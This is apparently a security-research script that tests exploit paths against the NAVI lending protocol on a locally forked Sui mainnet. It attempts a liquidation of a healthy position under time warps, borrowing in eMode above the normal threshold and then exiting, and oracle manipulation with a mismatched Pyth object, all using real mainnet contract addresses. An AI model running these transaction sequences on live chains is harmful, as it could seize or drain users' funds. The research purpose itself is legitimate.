// SuiForge Wave 11C track D — liquidation execution proof attempt.
// By SuiZero. Locally forked Sui mainnet state at PIN (env, fresh
// checkpoint required: archive seeding ages out in ~60 min).
// Exact state/execution — not network/time/randomness/economics.
// Only mainnet GREEN; manufactured setup (deal/warp) caps stamp YELLOW.
// Verdict is whatever executes: success amounts or precise fence.
import { writeFileSync } from 'node:fs';
import { Transaction } from '@mysten/sui/transactions';
import { createFork, selectCoinObjects, fetchObjects, objectContentBytes, contentUidOffset } from 'suiforge';
import { computeStamp } from 'suiforge/stamp';
import { PIN, ENGINE, ONE, SUI, USDC, WHALE, NAVI, CETUS, SEED_OBJECTS,
  depositSuiTx, borrowUsdcTx, liquidationTx, cetusSwapSuiToUsdcTx,
  deltaFor, eventTypes, abortInfo, gasOf } from './common.mjs';

const CERT = '0x549e8b69270defbfafd4f94e17ec44cdbdd99820b33bda2278dea3b9a32d3f55::cert::CERT';
const POOL_CERT = '0x9790c2c272e15b6bf9b341eb531ef16bcc8ed2b20dfda25d060bf47f5dd88d01';
const CETUS_CERT_SUI = '0x6c545e78638c8c1db7a48b282bb8ca79da107993fcb185f75cedc1f5adb2f535';
const CERT_FEED = '0x086bb5540047b3c77ae5e2f9b811c7ef085517a73510f776753c8ee83d19e62c';
const EXTRA = [POOL_CERT, CETUS_CERT_SUI,
  '0xd4fd7e094af9819b06ea3136c13a6ae8da184016b78cf19773ac26d2095793e2', // asset5 reserve DF
  '0x465501ba8e04ff00b7ff1a03843abb911de3854da1a684c9dfd906d7d7449776', // asset5 price DF
  '0xf6190c4d91a6626fc6b84e85d7804a7ae8f429293a0ba00398e3ef95a40a68f3', // asset5 feed DF
  '0x5a6705064d1ae953e0b7e63c5f3a4883bde8b6ad5d6732207fa8ad09b3ff33a1', // EMODE_KEY DF
  '0x58d6f690004ec0b90f2274cc52cff8c8ac173c3135a847601fdfc8fe585b8a63', // eMode pair 0 DF
];
const results = { pin: PIN, attempts: [], verdict: null };
const log = (...a) => console.log(...a);
function record(label, ok, extra = {}) {
  const row = { label, ok, ...extra };
  results.attempts.push(row);
  log(label, ok ? 'SUCCESS' : 'ABORT', JSON.stringify(extra).slice(0, 500));
  return row;
}
async function attempt(label, fn, describe) {
  try {
    const r = await fn();
    record(label, true, { digest: r.digest, gas: gasOf(r)?.toString(),
      events: eventTypes(r).map(e => e.split('::').pop()), ...(describe ? describe(r) : {}) });
    return r;
  } catch (e) {
    const a = abortInfo(e);
    record(label, false, { digest: a.digest, abortCode: a.abortCode, description: a.description });
    return null;
  }
}
async function sqrtOf(fork, pool) {
  const { objects } = await fetchObjects(fork, [pool]);
  const o = objects.get(pool); const b = await objectContentBytes(o);
  const off = contentUidOffset(b, pool);
  const v = new DataView(b.buffer, b.byteOffset + off + 32);
  return v.getBigUint64(44, true) + (v.getBigUint64(52, true) << 64n);
}
function refreshPairs(tx, pairs) {
  for (const [pyth, feed] of pairs) tx.moveCall({
    target: `${NAVI.oraclePkg}::oracle_pro::update_single_price_v3`,
    arguments: [tx.object('0x6'), tx.object(NAVI.oracleConfig), tx.object(NAVI.oracle),
      tx.object(NAVI.supra), tx.object(pyth), tx.object(NAVI.switchboard),
      tx.pure.address(feed)] });
}

const fork = await createFork({ network: 'mainnet', checkpoint: PIN,
  port: Number(process.env.PORT ?? 19247), dataDir: process.env.DATA_DIR ?? '.data-final',
  seedAddresses: [WHALE], seedObjects: [...SEED_OBJECTS, ...EXTRA],
  whale: WHALE, binaryPath: ENGINE });
const status = await fork.status();
log('fork status:', JSON.stringify(status));
results.epoch = status.epoch; results.timestampMs = status.timestampMs;
try {
  fork.phase('setup');
  const user = await fork.ephemeral(); await fork.deal(user.address, 15n * ONE);
  const liq = await fork.ephemeral(); await fork.deal(liq.address, 12n * ONE);
  log('user', user.address, 'liq', liq.address);
  results.user = user.address; results.liquidator = liq.address;
  const BASE = await fork.snapshot();
  fork.phase('exploit');

  // A. Cross-asset position: deposit 10 SUI, borrow USDC near max.
  //    Both-feed refresh in PTB prologue (closes Wave 11B USDC fence).
  const sqrtUsdc = await sqrtOf(fork, CETUS.pool);
  await attempt('liquidator swap 5 SUI->USDC (Cetus)',
    () => liq.execute(cetusSwapSuiToUsdcTx(5n * ONE, liq.address, sqrtUsdc * 2n)),
    () => ({}));
  log('liq USDC bal', String(await fork.balance(liq.address, USDC)));
  await attempt('user deposit 10 SUI', () => user.execute(depositSuiTx(10n * ONE)),
    r => ({ suiDelta: String(deltaFor(r, user.address, SUI)) }));
  let borrowed = 0n;
  for (const amt of [4_400_000n, 4_350_000n, 4_300_000n, 4_250_000n, 4_200_000n]) {
    const snap = await fork.snapshot();
    const r = await attempt(`user borrow USDC ${amt}`, () => user.execute(borrowUsdcTx(amt)),
      r => ({ usdcDelta: String(deltaFor(r, user.address, USDC)) }));
    if (r) { borrowed = amt; break; }
    await fork.revert(snap);
  }
  results.borrowedUsdc = borrowed.toString();
  const POS = await fork.snapshot();

  // B. Liquidate healthy cross-asset position + warp ladder.
  for (const warpSec of [0, 10, 30, 60, 86400]) {
    await fork.revert(POS);
    if (warpSec) { fork.phase('setup'); await fork.warp(warpSec); fork.phase('exploit'); }
    const coins = await selectCoinObjects(fork, liq.address, USDC);
    const r = await attempt(`liquidate repay 1,000,000 USDC seize SUI warp=${warpSec}s`,
      () => liq.execute(liquidationTx(coins[0].objectId, user.address, 1_000_000n)),
      r => ({ liqSuiDelta: String(deltaFor(r, liq.address, SUI)),
              liqUsdcDelta: String(deltaFor(r, liq.address, USDC)) }));
    if (r) results.liquidationSuccess = { warpSec, digest: r.digest };
  }

  // C. eMode-0: coll CERT (LTV90/LT93) debt SUI; borrow above normal
  //    CERT LT80, liquidate in-eMode, try exit eMode.
  await fork.revert(BASE); fork.phase('exploit');
  const sqrtCert = await sqrtOf(fork, CETUS_CERT_SUI);
  await attempt('user swap 10 SUI->CERT (Cetus)', async () => {
    const tx = new Transaction();
    const [certBal, suiBal, receipt] = tx.moveCall({
      target: `${CETUS.pkg}::pool::flash_swap`, typeArguments: [CERT, SUI],
      arguments: [tx.object(CETUS.config), tx.object(CETUS_CERT_SUI), tx.pure.bool(false),
        tx.pure.bool(true), tx.pure.u64(10n * ONE), tx.pure.u128(sqrtCert * 2n), tx.object('0x6')] });
    const [suiIn] = tx.splitCoins(tx.gas, [10n * ONE]);
    const [suiBalIn] = tx.moveCall({ target: '0x2::coin::into_balance', typeArguments: [SUI], arguments: [suiIn] });
    const [zeroCert] = tx.moveCall({ target: '0x2::balance::zero', typeArguments: [CERT], arguments: [] });
    tx.moveCall({ target: `${CETUS.pkg}::pool::repay_flash_swap`, typeArguments: [CERT, SUI],
      arguments: [tx.object(CETUS.config), tx.object(CETUS_CERT_SUI), zeroCert, suiBalIn, receipt] });
    const [certCoin] = tx.moveCall({ target: '0x2::coin::from_balance', typeArguments: [CERT], arguments: [certBal] });
    const [suiRem] = tx.moveCall({ target: '0x2::coin::from_balance', typeArguments: [SUI], arguments: [suiBal] });
    tx.transferObjects([certCoin, suiRem], user.address);
    return user.execute(tx);
  });
  const certBal = await fork.balance(user.address, CERT);
  log('user CERT bal', String(certBal));
  results.certBalance = certBal.toString();
  await attempt('user enter_emode 0', async () => {
    const tx = new Transaction();
    tx.moveCall({ target: `${NAVI.pkg}::lending::enter_emode`,
      arguments: [tx.object(NAVI.storage), tx.pure.u64(0n)] });
    return user.execute(tx);
  });
  await attempt('user deposit all CERT', async () => {
    const coins = await selectCoinObjects(fork, user.address, CERT);
    const tx = new Transaction();
    const [coin] = tx.splitCoins(tx.object(coins[0].objectId), [certBal]);
    tx.moveCall({ target: `${NAVI.pkg}::incentive_v3::entry_deposit`, typeArguments: [CERT],
      arguments: [tx.object('0x6'), tx.object(NAVI.storage), tx.object(POOL_CERT),
        tx.pure.u8(5), coin, tx.pure.u64(certBal), tx.object(NAVI.incV2), tx.object(NAVI.incV3)] });
    return user.execute(tx);
  }, r => ({ certDelta: String(deltaFor(r, user.address, CERT)) }));
  const emodeBorrow = certBal * 87n / 100n;
  await attempt(`user borrow SUI ${emodeBorrow} (87% of CERT units, eMode)`, async () => {
    const tx = new Transaction();
    refreshPairs(tx, [[NAVI.pythSui, NAVI.suiFeed], [NAVI.pythSui, CERT_FEED]]);
    tx.moveCall({ target: `${NAVI.pkg}::incentive_v3::entry_borrow_v2`, typeArguments: [SUI],
      arguments: [tx.object('0x6'), tx.object(NAVI.oracle), tx.object(NAVI.storage),
        tx.object(NAVI.poolSui), tx.pure.u8(0), tx.pure.u64(emodeBorrow),
        tx.object(NAVI.incV2), tx.object(NAVI.incV3), tx.object('0x5')] });
    return user.execute(tx);
  }, r => ({ suiDelta: String(deltaFor(r, user.address, SUI)) }));
  const liqEmode = async (label) => attempt(label, async () => {
    const tx = new Transaction();
    refreshPairs(tx, [[NAVI.pythSui, NAVI.suiFeed], [NAVI.pythSui, CERT_FEED]]);
    const [coin] = tx.splitCoins(tx.gas, [ONE]);
    tx.moveCall({ target: `${NAVI.pkg}::incentive_v3::entry_liquidation_v2`, typeArguments: [SUI, CERT],
      arguments: [tx.object('0x6'), tx.object(NAVI.oracle), tx.object(NAVI.storage),
        tx.pure.u8(0), tx.object(NAVI.poolSui), coin, tx.pure.u8(5), tx.object(POOL_CERT),
        tx.pure.address(user.address), tx.pure.u64(ONE),
        tx.object(NAVI.incV2), tx.object(NAVI.incV3), tx.object('0x5')] });
    return liq.execute(tx);
  }, r => ({ liqCertDelta: String(deltaFor(r, liq.address, CERT)),
            liqSuiDelta: String(deltaFor(r, liq.address, SUI)) }));
  await liqEmode('liquidate in-eMode repay 1 SUI seize CERT');
  await attempt('user exit_emode (position above normal LT80)', async () => {
    const tx = new Transaction();
    tx.moveCall({ target: `${NAVI.pkg}::lending::exit_emode`,
      arguments: [tx.object(NAVI.storage)] });
    return user.execute(tx);
  });

  // D. Oracle validation: mismatched Pyth object must not move price.
  await fork.revert(BASE); fork.phase('exploit');
  await attempt('refresh SUI feed with USDC Pyth object (mismatch)', async () => {
    const tx = new Transaction();
    refreshPairs(tx, [[NAVI.pythUsdc, NAVI.suiFeed]]);
    return user.execute(tx);
  });

  results.stamp = computeStamp(fork.taint, { network: 'mainnet' });
  results.verdict = results.liquidationSuccess
    ? 'LIQUIDATION EXECUTED'
    : 'FENCE: no liquidation execution reachable in attempted paths (see README)';
  log('stamp', JSON.stringify(results.stamp));
  log('verdict', results.verdict);
  writeFileSync(new URL('./results.json', import.meta.url),
    JSON.stringify(results, null, 2) + '\n');
  log('results.json written');
} finally { await fork.close(); }
